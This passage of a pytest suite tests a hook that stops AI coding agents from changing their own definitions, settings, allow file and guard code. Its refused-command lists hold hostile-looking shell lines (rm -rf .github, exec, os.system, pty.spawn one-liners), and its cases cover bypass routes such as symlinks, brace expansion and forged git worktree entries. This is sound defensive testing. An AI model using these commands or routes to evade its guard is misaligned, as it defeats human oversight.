# (docs/plans/PHASE_2_PLAN.md, CP2b). Test names carry the point, as CP2a's carry the finding.
# =====================================================================================

PROTECTED_TEXT = "is a guard file, an agent definition or hook setup"  # the start of protected_message's reason

# ---- R1 (T14i): a definition is recognised by the end of the path, inside or outside the project

R1_REFUSED = [
    "/m/.claude/agents/coder.md",
    "/m/.claude/settings.json",
    "/m/.claude/settings.local.json",
    "../../../.claude/agents/coder.md",
    "/M/.CLAUDE/Agents/coder.md",
    "/m/.claude/skills/fix-bug/SKILL.md",
    "/m/.github/agents/coder.agent.md",
    "/m/.github/hooks/manifold-guard.json",
]
R1_ALLOWED = ["/m/docs/agents/a.md", "/m/not.claude/agents/a.md", "/m/.claude/agents/sub/dir/a.txt"]


@pytest.mark.parametrize("agent", AGENTS_ALL)
@pytest.mark.parametrize("path", R1_REFUSED)
def test_r1_a_definition_outside_the_project_is_refused_for_every_agent(agent, path):
    allowed, message = guard.classify_write(agent, path, True)
    assert allowed is False, (agent, path)
    assert "path exception" in message, message


@pytest.mark.parametrize("agent", AGENTS_ALL)
def test_r1_the_exception_file_outside_the_project_stays_refused_with_and_without_an_exception(agent):
    path = "/m/.manifold/guard-allow.json"
    assert guard.classify_write(agent, path, True)[0] is False
    for entry in (path_entry(".*", TODAY.isoformat()), dict(ENTRY, pattern=".*")):
        assert guard.classify_write(agent, path, True, allow=[entry])[0] is False, (agent, entry)


@pytest.mark.parametrize("path", R1_ALLOWED)
def test_r1_a_path_that_only_looks_like_a_definition_is_not_refused(path):
    assert guard.classify_write("coder", path, True)[0] is True, path


def test_r1_a_path_exception_for_a_path_outside_the_project_must_match_the_whole_path():
    path = "/m/.claude/agents/coder.md"
    whole = path_entry(r".*/\.claude/agents/coder\.md", TOMORROW.isoformat())
    assert guard.classify_write("coder", path, True, allow=[whole]) == (True, "")
    relative = path_entry(r"\.claude/agents/coder\.md", TOMORROW.isoformat())
    assert guard.classify_write("coder", path, True, allow=[relative])[0] is False


def _two_directories(tmp_path):
    project, main_checkout = tmp_path / "project", tmp_path / "main"
    (project / ".manifold").mkdir(parents=True)
    (main_checkout / ".claude" / "agents").mkdir(parents=True)
    return project, main_checkout


def test_r1_through_main_a_write_to_the_main_checkout_beside_the_project_exits_2(tmp_path):
    project, main_checkout = _two_directories(tmp_path)
    cases = [
        {"tool_name": "Write", "tool_input": {"file_path": str(main_checkout / ".claude" / "agents" / "coder.md")}},
        {"tool_name": "Edit", "tool_input": {"file_path": str(main_checkout / ".claude" / "settings.json")}},
        {"tool_name": "Write", "tool_input": {"file_path": "../main/.claude/agents/coder.md"}},
    ]
    for payload in cases:
        p = run_main(project, dict(payload, agent_type="coder"))
        assert p.returncode == 2, payload
        assert "path exception" in p.stderr


def test_r1_through_main_a_symlink_to_the_main_checkouts_agents_is_refused(tmp_path):
    project, main_checkout = _two_directories(tmp_path)
    link = project / "link"
    link.symlink_to(main_checkout / ".claude" / "agents", target_is_directory=True)
    p = run_main(project, {"tool_name": "Write", "tool_input": {"file_path": str(link / "coder.md")}})
    assert p.returncode == 2
    assert "path exception" in p.stderr


def test_r1_through_main_without_a_project_dir_variable_and_a_subdirectory_cwd_an_absolute_definition_is_refused(tmp_path):
    project = tmp_path / "project"
    (project / ".claude" / "agents").mkdir(parents=True)
    (project / "sub").mkdir()
    payload = {"tool_name": "Write", "cwd": str(project / "sub"),
               "tool_input": {"file_path": str(project / ".claude" / "agents" / "coder.md")}}
    p = run_main(project, payload, project_dir=False, cwd=tmp_path)
    assert p.returncode == 2
    assert "path exception" in p.stderr


# ---- R8 (T14i): a broken allow file grants nothing and does not take the guard down; "2026-11-07\n" is not a date

def test_r8_a_deeply_nested_allow_file_is_a_problem_not_an_exception(tmp_path):
    (tmp_path / ".manifold").mkdir()
    (tmp_path / ".manifold" / "guard-allow.json").write_text("[" * 5000)
    entries, problem = guard.load_allow(str(tmp_path))
    assert entries == []
    assert problem and ".manifold/guard-allow.json" in problem and "grants no exception" in problem


def test_r8_through_main_a_deeply_nested_allow_file_does_not_block_an_ordinary_write_but_refuses_a_definition(tmp_path):
    (tmp_path / ".manifold").mkdir()
    (tmp_path / ".manifold" / "guard-allow.json").write_text("[" * 5000)
    ordinary = {"tool_name": "Write", "tool_input": {"file_path": str(tmp_path / "server" / "app.py")}}
    assert run_main(tmp_path, ordinary).returncode == 0
    definition = {"tool_name": "Write", "tool_input": {"file_path": str(tmp_path / ".claude" / "agents" / "coder.md")}}
    p = run_main(tmp_path, definition)
    assert p.returncode == 2
    assert "could not read .manifold/guard-allow.json" in p.stderr and "Manifold guard failed" not in p.stderr


def test_r8_a_date_with_a_trailing_newline_is_not_a_date():
    assert guard.parse_expires("2026-11-07\n") is None
    assert guard.parse_expires("2026-11-07") == datetime.date(2026, 11, 7)


def test_r8_a_path_exception_whose_expires_has_a_trailing_newline_grants_nothing():
    path = ".claude/agents/coder.md"
    entry = path_entry(r"\.claude/agents/coder\.md", TOMORROW.isoformat() + "\n")
    allowed, message = guard.classify_write("coder", path, True, allow=[entry])
    assert allowed is False
    assert "no valid expires date" in message


# ---- R2, R6, R4 (T14j, T14k): shell lines that are refused

# The protected-file message (a protected name is on the line).
R_REFUSED_PROTECTED = [
    # R2: brace expansion
    "cp a .manifold/guard-allow.js{on,x}",
    "rm .manifold/hooks/gua{rd.py,x}",
    "rm .cla{ude,}/agents/coder.md",
    "rm {.claude,x}/agents/coder.md",
    # R6: .github itself
    "rm -rf .github",
    "rm -rf ./.github/",
    "mv .github /x",
    # R4: a protected name inside code is refused whatever the API (reading goes through cat or the Read tool)
    "python3 -c \"import subprocess; subprocess.run(['rm','.manifold/guard-allow.json'])\"",
    "python3 -c \"print(open('.claude/settings.json').read())\"",
    "python3 - <<< \"print('.manifold/guard-log.jsonl')\"",
    "node -e \"x('.manifold/hooks/guard.py')\"",
    # R9 (kept): a copy or move that writes a protected name, and the copy into a protected directory
    "cp a .claude/agents/coder.md",
    "cp -t .claude/agents a",
    "mv .claude/agents/coder.md ~/x",
]

# The shell-write message (the line writes, copies, moves or runs a command).
R_REFUSED_SHELL = [
    "python3 -c \"__import__('os').system('x')\"",
    "python3 -c \"exec('x')\"",
    "python3 -c \"eval('x')\"",
    "python3 -c \"import os; os.open('f', os.O_WRONLY)\"",
    "python3 -c \"import fileinput; fileinput.input(inplace=True)\"",
    "python3 -c \"import importlib; importlib.import_module('os')\"",
    "python3 -c \"import logging; logging.FileHandler('f')\"",
    "python3 -c \"import pty; pty.spawn(['x'])\"",
    "python3 -c \"from pathlib import Path; Path('f').replace('g')\"",
    "sed -i s/a/b/ .claude/agents/coder.md",
    "jq . a > .claude/settings.json",
]

R_ALLOWED = [
    # R6: the directory itself is protected against the shell, its other contents are not
    "ls .github",
    "git add .github",
    "touch .github/workflows/ci.yml",
    # R2: a brace that is not a comma list
    "cat {a,b}.txt",
    "find . -exec grep x {} +",
    # R9: the read-only look and the copy out
    "sed -n 5p .claude/agents/coder.md",
    "jq . .claude/settings.json",
    "awk 'NR==5' .claude/agents/coder.md",
    "comm a .claude/agents/coder.md",
    "cp .claude/agents/coder.md ~/backup.md",
    "cp -r .claude ~/backup",
    "python3 -c 'print(\"a\".replace(\"a\",\"b\"))'",
]


@pytest.mark.parametrize("command", R_REFUSED_PROTECTED)
def test_r2_r4_r6_a_command_that_names_a_protected_path_is_refused_with_the_protected_message(command):
    allowed, message = guard.classify_bash(command)
    assert allowed is False, command
    assert PROTECTED_TEXT in message, message


@pytest.mark.parametrize("command", R_REFUSED_SHELL)
def test_r4_r9_code_and_write_forms_are_refused_with_the_shell_message(command):
    allowed, message = guard.classify_bash(command)
    assert allowed is False, command
    assert "Write" in message and "Edit" in message and ".manifold/scratch/" in message, message


@pytest.mark.parametrize("command", R_ALLOWED)
def test_r6_r9_the_read_only_look_and_the_copy_out_stay_allowed(command):
    allowed, message = guard.classify_bash(command)
    assert allowed is True, (command, message)


# ---- T31 (INT-22): the coordinator's write allowlist. The coordinator is default-deny in the guard, so the
# refusal cases below were expected to pass at once; the one that fails first is the new skill folder.

COORDINATOR_REFUSED = [
    "docs/plans/PHASE_2_PLAN.md", "docs/plans/PHASE_2_TEST_PLAN.md", "docs/plans/REVIEW_PLAN_2.md",
    "server/app.py", "bundles/base/tests/test_x.py", "bundles/base/agents/coder.agent.md",
    "REVIEW.md", "AGENTS.md", "CLAUDE.md", "docs/templates/PULL_REQUEST_TEMPLATE.md",
    "docs/process/REVIEW_CYCLE.md", "docs/agents/harness-capabilities.md", "docs/agents/sub/x-failures.md",
    ".manifold/scratch/probe.py", "intent/notes.md", "intent/sub/INT-30-x.md",
]


@pytest.mark.parametrize("path", COORDINATOR_REFUSED)
@pytest.mark.parametrize("exists", [True, False])
def test_t31_the_coordinator_cannot_write_plans_reviews_source_tests_or_documents(path, exists):
    allowed, message = guard.classify_write("coordinator", path, exists)
    assert allowed is False, path
    assert "coordinator" in message and "failures" in message and "INT-" in message


@pytest.mark.parametrize("path,exists", [
    ("docs/agents/claude-desktop-failures.md", True), ("docs/agents/claude-desktop-failures.md", False),
    ("docs/agents/vscode-copilot-failures.md", True), ("docs/agents/cli-failures.md", False),
    ("intent/INT-31-gap.md", False),
])
def test_t31_the_coordinator_may_append_to_failure_records_and_create_a_draft_intent(path, exists):
    assert guard.classify_write("coordinator", path, exists) == (True, "")


@pytest.mark.parametrize("tool", ["Write", "Edit", "MultiEdit", "NotebookEdit"])
@pytest.mark.parametrize("name", ["docs/plans/PHASE_2_PLAN.md", "server/app.py", "bundles/base/tests/test_x.py"])
def test_t31_a_coordinator_write_to_a_plan_source_or_test_is_refused_by_the_hook_and_logged(tmp_path, tool, name):
    payload = {"tool_name": tool, "agent_type": "coordinator", "tool_input": {"file_path": str(tmp_path / name)}}
    p = run_hook(tmp_path, payload)
    assert p.returncode == 2 and "coordinator" in p.stderr
    (entry,) = log_lines(tmp_path)
    assert entry["agent_type"] == "coordinator" and entry["tool"] == tool


def test_t31_the_coordinators_skill_file_is_protected_like_every_other_skill_file():
    # the guard cannot import build.py; T32 adds the coordinate-cycle skill, so the guard's list must name it
    path = ".claude/skills/coordinate-cycle/SKILL.md"
    for agent in AGENTS_ALL:
        allowed, message = guard.classify_write(agent, path, True)
        assert allowed is False, agent
        assert "path exception" in message
    assert "coordinate-cycle" in guard.SKILL_DIRS


# ---- worktrees: the hook's project directory is the main checkout, the agent works in a checkout under it.
# Structure follows the test_r1_through_main_* tests (run_main with a project directory and a payload).

def _main_with_worktrees(tmp_path):
    """A main checkout (project directory) with two linked worktrees under .claude/worktrees/, each with a `.git` file."""
    main = tmp_path / "main"
    (main / ".git").mkdir(parents=True)
    trees = [_add_worktree(main, main / ".claude" / "worktrees" / name, name) for name in ("wt-a", "wt-b")]
    return main, trees[0], trees[1]


def _add_worktree(main, wt, name):
    """A linked worktree of `main` at `wt`, laid out as git does: a `.git` file pointing at `.git/worktrees/<name>`,
    which holds `commondir` and a `gitdir` file pointing back at the worktree's `.git` file."""
    (wt / "docs" / "plans").mkdir(parents=True)
    (wt / "docs" / "agents").mkdir(parents=True)
    (wt / "intent").mkdir()
    (wt / ".claude" / "agents").mkdir(parents=True)
    (wt / ".manifold" / "hooks").mkdir(parents=True)
    gitdir = main / ".git" / "worktrees" / name
    gitdir.mkdir(parents=True)
    (gitdir / "commondir").write_text("../..\n")
    (gitdir / "gitdir").write_text("%s\n" % (wt / ".git"))
    (wt / ".git").write_text("gitdir: %s\n" % gitdir)
    return wt


def _other_repository(tmp_path):
    other = tmp_path / "other"
    (other / ".git").mkdir(parents=True)
    (other / "docs" / "plans").mkdir(parents=True)
    (other / "docs" / "agents").mkdir(parents=True)
    return other


def _write_payload(agent, path, tool="Write"):
    return {"tool_name": tool, "tool_input": {"file_path": str(path)}, "agent_type": agent}


def test_wt_a_reviewer_may_write_its_review_file_in_a_worktree_under_the_project_directory(tmp_path):
    main, wt, _ = _main_with_worktrees(tmp_path)
    p = run_main(main, _write_payload("reviewer", wt / "docs" / "plans" / "REVIEW_PLAN_3.md"))
    assert p.returncode == 0, p.stderr
    assert log_lines(main) == []


def test_wt_a_coordinator_may_write_its_failures_record_and_a_new_draft_in_a_worktree(tmp_path):
    main, wt, _ = _main_with_worktrees(tmp_path)
    for path in (wt / "docs" / "agents" / "claude-desktop-failures.md", wt / "intent" / "INT-31-gap.md"):
        p = run_main(main, _write_payload("coordinator", path))
        assert p.returncode == 0, (path, p.stderr)
    (wt / "intent" / "INT-1-old.md").write_text("x")
    assert run_main(main, _write_payload("coordinator", wt / "intent" / "INT-1-old.md")).returncode == 2


@pytest.mark.parametrize("name", ["docs/plans/PHASE_3_PLAN.md", "server/app.py", "docs/plans/sub/REVIEW_PLAN_3.md",
                                  "docs/plans/REVIEW_PLAN_x.md"])
def test_wt_a_reviewer_is_refused_any_other_path_in_a_worktree(tmp_path, name):
    main, wt, _ = _main_with_worktrees(tmp_path)
    p = run_main(main, _write_payload("reviewer", wt / name))
    assert p.returncode == 2
    assert "may write only" in p.stderr
    assert log_lines(main)[-1]["rule"] == "write-allowlist"


def test_wt_a_directory_without_a_git_entry_under_the_project_is_not_a_checkout(tmp_path):
    main, wt, _ = _main_with_worktrees(tmp_path)
    (main / "sub" / "docs" / "plans").mkdir(parents=True)
    p = run_main(main, _write_payload("reviewer", main / "sub" / "docs" / "plans" / "REVIEW_PLAN_3.md"))
    assert p.returncode == 2


def test_wt_a_reviewer_still_writes_its_review_file_in_the_main_checkout(tmp_path):
    main, _, _ = _main_with_worktrees(tmp_path)
    (main / "docs" / "plans").mkdir(parents=True)
    assert run_main(main, _write_payload("reviewer", main / "docs" / "plans" / "REVIEW_PLAN_3.md")).returncode == 0
    assert run_main(main, _write_payload("reviewer", main / "docs" / "plans" / "PHASE_3_PLAN.md")).returncode == 2


@pytest.mark.parametrize("agent", ["reviewer", "coordinator", "coder", ""])
@pytest.mark.parametrize("rel", [".manifold/guard-allow.json", ".manifold/guard-log.jsonl", ".manifold/hooks/guard.py"])
def test_wt_the_manifold_files_stay_protected_in_the_main_checkout_and_in_a_worktree(tmp_path, agent, rel):
    main, wt, _ = _main_with_worktrees(tmp_path)
    for base in (main, wt):
        p = run_main(main, _write_payload(agent, base / rel, tool="Edit"))
        assert p.returncode == 2, (base, rel)
        assert log_lines(main)[-1]["rule"] == "protected-file"


@pytest.mark.parametrize("agent", ["reviewer", "coordinator", "coder", ""])
@pytest.mark.parametrize("rel", [".claude/agents/coder.md", ".claude/settings.json",
                                 ".claude/skills/fix-bug/SKILL.md", ".github/agents/coder.agent.md"])
def test_wt_agent_definitions_stay_protected_in_the_main_checkout_and_in_a_worktree(tmp_path, agent, rel):
    main, wt, _ = _main_with_worktrees(tmp_path)
    for base in (main, wt):
        p = run_main(main, _write_payload(agent, base / rel))
        assert p.returncode == 2, (base, rel)
        assert "path exception" in p.stderr


def test_wt_a_path_exception_for_a_definition_still_needs_to_match_the_path_as_the_guard_sees_it(tmp_path):
    main, wt, _ = _main_with_worktrees(tmp_path)
    (main / ".manifold").mkdir(exist_ok=True)
    entry = dict(ENTRY, scope="path", pattern=r"\.claude/worktrees/wt-a/\.claude/agents/coder\.md",
                 expires=TOMORROW.isoformat())
    (main / ".manifold" / "guard-allow.json").write_text(json.dumps([entry]))
    assert run_main(main, _write_payload("coder", wt / ".claude" / "agents" / "coder.md")).returncode == 0
    assert run_main(main, _write_payload("coder", main / ".claude" / "agents" / "coder.md")).returncode == 2


def test_wt_a_write_into_another_worktrees_definitions_is_refused_from_either_project_directory(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    target = wt_b / ".claude" / "agents" / "coder.md"
    for project in (main, wt_a):  # the hook's project directory is the main checkout or the worktree the agent works in
        p = run_main(project, _write_payload("coder", target))
        assert p.returncode == 2, project
        assert "path exception" in p.stderr
    p = run_main(wt_a, _write_payload("coder", main / ".claude" / "agents" / "coder.md"))
    assert p.returncode == 2


def test_wt_a_symlink_in_a_worktree_to_another_checkouts_definitions_is_refused(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    (wt_a / "docs" / "plans" / "link").symlink_to(wt_b / ".claude" / "agents", target_is_directory=True)
    (wt_a / "docs" / "plans" / "mainlink").symlink_to(main / ".manifold", target_is_directory=True)
    for given in ("link/coder.md", "mainlink/guard-allow.json"):
        for agent in ("reviewer", "coder"):
            p = run_main(main, _write_payload(agent, wt_a / "docs" / "plans" / given))
            assert p.returncode == 2, (agent, given)


def test_wt_a_symlink_that_makes_a_review_file_land_outside_the_worktree_is_refused(tmp_path):
    main, wt_a, _ = _main_with_worktrees(tmp_path)
    (main / "docs" / "plans").mkdir(parents=True)
    (wt_a / "docs" / "plans" / "REVIEW_PLAN_3.md").symlink_to(main / "docs" / "plans" / "PHASE_3_PLAN.md")
    p = run_main(main, _write_payload("reviewer", wt_a / "docs" / "plans" / "REVIEW_PLAN_3.md"))
    assert p.returncode == 2


def test_wt_a_planted_git_entry_inside_a_definitions_folder_does_not_lift_the_protection(tmp_path):
    main, wt, _ = _main_with_worktrees(tmp_path)
    (wt / ".claude" / "agents" / ".git").write_text("gitdir: elsewhere\n")
    (main / ".manifold" / "hooks").mkdir(parents=True)
    (main / ".manifold" / "hooks" / ".git").write_text("gitdir: elsewhere\n")
    cases = [wt / ".claude" / "agents" / "coder.md", main / ".manifold" / "hooks" / "guard.py"]
    for agent in ("reviewer", "coder", ""):
        for target in cases:
            assert run_main(main, _write_payload(agent, target)).returncode == 2, (agent, target)


def test_wt_an_error_in_the_checkout_lookup_blocks_the_call(monkeypatch, tmp_path, capsys):
    main, wt, _ = _main_with_worktrees(tmp_path)

    def boom(*a, **k):
        raise OSError("lookup failed")
    monkeypatch.setattr(guard.os.path, "lexists", boom)
    rc = _call_main_in_process(monkeypatch, main, "claude", _write_payload("reviewer", wt / "docs" / "plans" / "REVIEW_PLAN_3.md"))
    assert rc == 2 and "Manifold guard failed" in capsys.readouterr().err


def test_wt_the_exception_file_and_the_log_belong_to_the_project_directory_not_the_worktree(tmp_path):
    main, wt, _ = _main_with_worktrees(tmp_path)
    (main / ".manifold").mkdir(exist_ok=True)
    (wt / ".manifold" / "guard-allow.json").write_text(json.dumps([dict(ENTRY, pattern="echo x > f")]))  # a worktree's own file grants nothing
    bash = {"tool_name": "Bash", "tool_input": {"command": "echo x > f"}, "cwd": str(wt)}
    assert run_main(main, bash).returncode == 2
    assert len(log_lines(main)) == 1 and not (wt / ".manifold" / "guard-log.jsonl").exists()


# ---- sibling checkouts: the hook's project directory is one checkout (here a worktree), the agent works in another
# checkout of the same repository, wherever it sits on disk (the observed refusal of a review file in a sibling worktree).

def test_wt_sibling_a_reviewer_may_write_its_review_file_in_another_worktree_of_the_same_repository(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    target = wt_b / "docs" / "plans" / "REVIEW_PLAN_3.md"
    for project in (wt_a, main):
        p = run_main(project, _write_payload("reviewer", target))
        assert p.returncode == 0, (project, p.stderr)
        assert log_lines(project) == []
    # and into the main checkout from a worktree
    assert run_main(wt_a, _write_payload("reviewer", main / "docs" / "plans" / "REVIEW_PLAN_3.md")).returncode == 0


def test_wt_sibling_a_worktree_outside_the_project_directory_tree_counts_too(tmp_path):
    main, wt_a, _ = _main_with_worktrees(tmp_path)
    far = _add_worktree(main, tmp_path / "elsewhere" / "far", "far")
    assert run_main(wt_a, _write_payload("reviewer", far / "docs" / "plans" / "REVIEW_PLAN_3.md")).returncode == 0
    assert run_main(wt_a, _write_payload("coordinator", far / "docs" / "agents" / "cli-failures.md")).returncode == 0
    assert run_main(wt_a, _write_payload("reviewer", far / "server" / "app.py")).returncode == 2


def test_wt_sibling_a_coordinator_may_write_failures_and_a_new_draft_in_another_worktree(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    for path in (wt_b / "docs" / "agents" / "claude-desktop-failures.md", wt_b / "intent" / "INT-31-gap.md"):
        assert run_main(wt_a, _write_payload("coordinator", path)).returncode == 0, path
    (wt_b / "intent" / "INT-1-old.md").write_text("x")
    assert run_main(wt_a, _write_payload("coordinator", wt_b / "intent" / "INT-1-old.md")).returncode == 2


@pytest.mark.parametrize("name", ["docs/plans/PHASE_3_PLAN.md", "server/app.py", "docs/plans/REVIEW_PLAN_x.md"])
def test_wt_sibling_a_reviewer_is_refused_any_other_path_in_another_worktree(tmp_path, name):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    p = run_main(wt_a, _write_payload("reviewer", wt_b / name))
    assert p.returncode == 2
    assert "may write only" in p.stderr
    assert log_lines(wt_a)[-1]["rule"] == "write-allowlist"


@pytest.mark.parametrize("agent", ["reviewer", "coordinator", "coder", ""])
@pytest.mark.parametrize("rel", [".manifold/guard-allow.json", ".manifold/guard-log.jsonl", ".manifold/hooks/guard.py",
                                 ".claude/agents/coder.md", ".claude/settings.json", ".claude/skills/fix-bug/SKILL.md"])
def test_wt_sibling_protected_files_and_definitions_stay_protected_in_every_checkout(tmp_path, agent, rel):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    for base in (wt_a, wt_b, main):
        assert run_main(wt_a, _write_payload(agent, base / rel)).returncode == 2, (base, rel)


def test_wt_sibling_a_checkout_of_a_different_repository_stays_refused(tmp_path):
    main, wt_a, _ = _main_with_worktrees(tmp_path)
    other = _other_repository(tmp_path)
    for agent, rel in (("reviewer", "docs/plans/REVIEW_PLAN_3.md"), ("coordinator", "docs/agents/cli-failures.md")):
        p = run_main(wt_a, _write_payload(agent, other / rel))
        assert p.returncode == 2, agent
        assert str(other) in p.stderr  # judged as a path outside the project, as given
    other_wt = _add_worktree(other, tmp_path / "other-wt", "ow")
    assert run_main(wt_a, _write_payload("reviewer", other_wt / "docs" / "plans" / "REVIEW_PLAN_3.md")).returncode == 2


def test_wt_sibling_a_forged_git_entry_is_not_accepted(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    real_common = main / ".git"
    review = "docs/plans/REVIEW_PLAN_3.md"
    # 1. a `.git` file that points at a real worktree's git directory: the back-link names the real worktree, not this one
    f1 = tmp_path / "forged1"
    (f1 / "docs" / "plans").mkdir(parents=True)
    (f1 / ".git").write_text("gitdir: %s\n" % (real_common / "worktrees" / "wt-b"))
    # 2. a `.git` file with its own git directory whose `commondir` names the real repository and whose back-link is right
    f2 = tmp_path / "forged2"
    (f2 / "docs" / "plans").mkdir(parents=True)
    (tmp_path / "forged2-gitdir").mkdir()
    (tmp_path / "forged2-gitdir" / "commondir").write_text(str(real_common) + "\n")
    (tmp_path / "forged2-gitdir" / "gitdir").write_text("%s\n" % (f2 / ".git"))
    (f2 / ".git").write_text("gitdir: %s\n" % (tmp_path / "forged2-gitdir"))
    # 3. a `.git` directory (a repository of its own, never the same one)
    f3 = tmp_path / "forged3"
    (f3 / ".git").mkdir(parents=True)
    (f3 / "docs" / "plans").mkdir(parents=True)
    # 4. a `.git` file with garbage in it, and one whose git directory does not exist
    f4 = tmp_path / "forged4"
    (f4 / "docs" / "plans").mkdir(parents=True)
    (f4 / ".git").write_text("not a gitdir line\n")
    f5 = tmp_path / "forged5"
    (f5 / "docs" / "plans").mkdir(parents=True)
    (f5 / ".git").write_text("gitdir: %s\n" % (tmp_path / "does-not-exist"))
    for forged in (f1, f2, f3, f4, f5):
        for project in (wt_a, main):
            p = run_main(project, _write_payload("reviewer", forged / review))
            assert p.returncode == 2, (forged, project)


def test_wt_sibling_a_symlink_to_another_repository_is_refused(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    other = _other_repository(tmp_path)
    (wt_b / "docs" / "plans" / "REVIEW_PLAN_3.md").symlink_to(other / "docs" / "plans" / "REVIEW_PLAN_3.md")
    assert run_main(wt_a, _write_payload("reviewer", wt_b / "docs" / "plans" / "REVIEW_PLAN_3.md")).returncode == 2


def test_wt_sibling_an_error_while_reading_the_git_entry_blocks_the_call(monkeypatch, tmp_path, capsys):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)

    def boom(*a, **k):
        raise OSError("lookup failed")
    monkeypatch.setattr(guard.os.path, "lexists", boom)
    rc = _call_main_in_process(monkeypatch, wt_a, "claude", _write_payload("reviewer", wt_b / "docs" / "plans" / "REVIEW_PLAN_3.md"))
    assert rc == 2 and "Manifold guard failed" in capsys.readouterr().err


def test_wt_sibling_the_exception_file_and_the_log_stay_the_project_directorys_own(tmp_path):
    main, wt_a, wt_b = _main_with_worktrees(tmp_path)
    p = run_main(wt_a, _write_payload("reviewer", wt_b / "server" / "app.py"))
    assert p.returncode == 2
    assert len(log_lines(wt_a)) == 1 and not (wt_b / ".manifold" / "guard-log.jsonl").exists()


# ---- INT-30: the review names by intent, and the coordinator's "delivered" edit of an intent's or a plan's status.

@pytest.mark.parametrize("path", [
    "docs/plans/INT-30_REVIEW.md", "docs/plans/INT-30_REVIEW_naming.md", "docs/plans/REVIEW_login-timeout.md",
    "docs/plans/REVIEW_PLAN_1.md", "docs/plans/REVIEW_PLAN_12.md",
])
def test_int30_the_reviewer_may_write_every_review_name_form(path):
    for exists in (True, False):
        assert guard.classify_write("reviewer", path, exists) == (True, "")


@pytest.mark.parametrize("path", [
    "docs/plans/INT-30_PLAN.md", "docs/plans/INT-30_review.md", "docs/plans/INT-30_TEST_PLAN.md",
    "docs/plans/INT-30_REVIEW_.md", "docs/plans/INT-30_REVIEW_Naming.md", "docs/plans/INT-30_REVIEW_a_b.md",
    "docs/plans/INT-_REVIEW.md", "docs/plans/REVIEW_.md", "docs/plans/REVIEW_a--b.md", "docs/plans/sub/INT-30_REVIEW.md",
    "docs/plans/INT-30_REVIEW.md.bak", "docs/plans/INT-30_REVIEW.md\n", "intent/INT-30_REVIEW.md",
])
def test_int30_the_reviewer_is_refused_anything_that_only_looks_like_a_review_name(path):
    allowed, message = guard.classify_write("reviewer", path, True)
    assert allowed is False
    assert "REVIEW_PLAN_" in message and "INT-<n>_REVIEW" in message


INTENT_DOC = ("---\nid: INT-30\nstatus: in progress\naccepted_by: <slug>\n---\n\n# Intent\n\n"
              "status: in progress\n")
PLAN_DOC = ("# plan\n\n**Approved by:** Pat on 2026-01-02\n**Status:** in progress\n\n## Tasks\n\n"
            "### Task 1 - x\n**Todo:** [ ]\n\n**Status:** in progress\n")
INTENT_REL, PLAN_REL = "intent/INT-30-x.md", "docs/plans/INT-30_PLAN.md"


def _edit(tmp_path, rel, old, new, content=None, agent="coordinator", tool="Edit", client="claude", **more):
    """Run the hook on an Edit of `rel`, which holds `content` (the intent or plan document by default)."""
    path = tmp_path / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content if content is not None else (INTENT_DOC if rel.startswith("intent/") else PLAN_DOC),
                    encoding="utf-8", newline="")
    tool_input = dict({"file_path": str(path), "old_string": old, "new_string": new}, **more)
    return run_hook(tmp_path, {"tool_name": tool, "agent_type": agent, "tool_input": tool_input}, client=client)


INTENT_OLD = "status: in progress\naccepted_by: <slug>\n"
PLAN_OLD = "**Approved by:** Pat on 2026-01-02\n**Status:** in progress\n"


@pytest.mark.parametrize("rel, old, new", [
    (INTENT_REL, INTENT_OLD, "status: implemented\naccepted_by: <slug>\n"),
    (INTENT_REL, INTENT_OLD, "status: implemented\ndelivered_by: pull request 45\naccepted_by: <slug>\n"),
    (PLAN_REL, PLAN_OLD, "**Approved by:** Pat on 2026-01-02\n**Status:** implemented\n"),
    (PLAN_REL, PLAN_OLD, "**Approved by:** Pat on 2026-01-02\n**Status:** implemented\n**Delivered by:** #45\n"),
    (PLAN_REL, PLAN_OLD, "**Delivered by:** #45\n**Approved by:** Pat on 2026-01-02\n**Status:** implemented\n"),
    ("docs/plans/PHASE_7_PLAN.md", PLAN_OLD, PLAN_OLD.replace("in progress", "implemented")),
    ("docs/plans/PLAN_login-timeout.md", PLAN_OLD, PLAN_OLD.replace("in progress", "implemented")),
    ("docs/plans/INT-30_PLAN_naming.md", PLAN_OLD, PLAN_OLD.replace("in progress", "implemented")),
])
def test_int30_the_coordinator_may_mark_an_intent_or_a_plan_delivered(tmp_path, rel, old, new):
    p = _edit(tmp_path, rel, old, new)
    assert (p.returncode, p.stderr) == (0, "")
    assert log_lines(tmp_path) == []


def _done(old):
    return old.replace("in progress", "implemented")


def _plan_with(line):
    return PLAN_DOC.replace("**Status:** in progress\n", "**Status:** in progress\n" + line + "\n", 1)


def _intent_with(line):
    return INTENT_DOC.replace("accepted_by: <slug>\n", "accepted_by: <slug>\n" + line + "\n", 1)


REFUSED_DELIVERY = {
    "a second delivered by line in a plan": (
        PLAN_REL, PLAN_OLD, _done(PLAN_OLD) + "**Delivered by:** #45\n", _plan_with("**Delivered by:** #44")),
    "a second delivered by line in an intent": (
        INTENT_REL, INTENT_OLD, "status: implemented\ndelivered_by: pull request 45\naccepted_by: <slug>\n",
        _intent_with("delivered_by: pull request 44")),
    "a delivered by line beside an empty one in a plan": (
        PLAN_REL, PLAN_OLD, _done(PLAN_OLD) + "**Delivered by:** #45\n", _plan_with("**Delivered by:**")),
    "a delivered by line beside an empty one in an intent": (
        INTENT_REL, INTENT_OLD, "status: implemented\ndelivered_by: pull request 45\naccepted_by: <slug>\n",
        _intent_with("delivered_by:")),
    "a delivered by line beside a placeholder": (
        INTENT_REL, INTENT_OLD, "status: implemented\ndelivered_by: pull request 45\naccepted_by: <slug>\n",
        _intent_with('delivered_by: "<pull request>"')),
    "draft to implemented": (PLAN_REL, "**Status:** draft\n", "**Status:** implemented\n",
                             PLAN_DOC.replace("**Status:** in progress", "**Status:** draft", 1)),
    "accepted_by changed too": (INTENT_REL, INTENT_OLD, "status: implemented\naccepted_by: Pat\n", None),
    "Approved by changed too": (PLAN_REL, PLAN_OLD, _done(PLAN_OLD).replace("Pat", "Sam"), None),
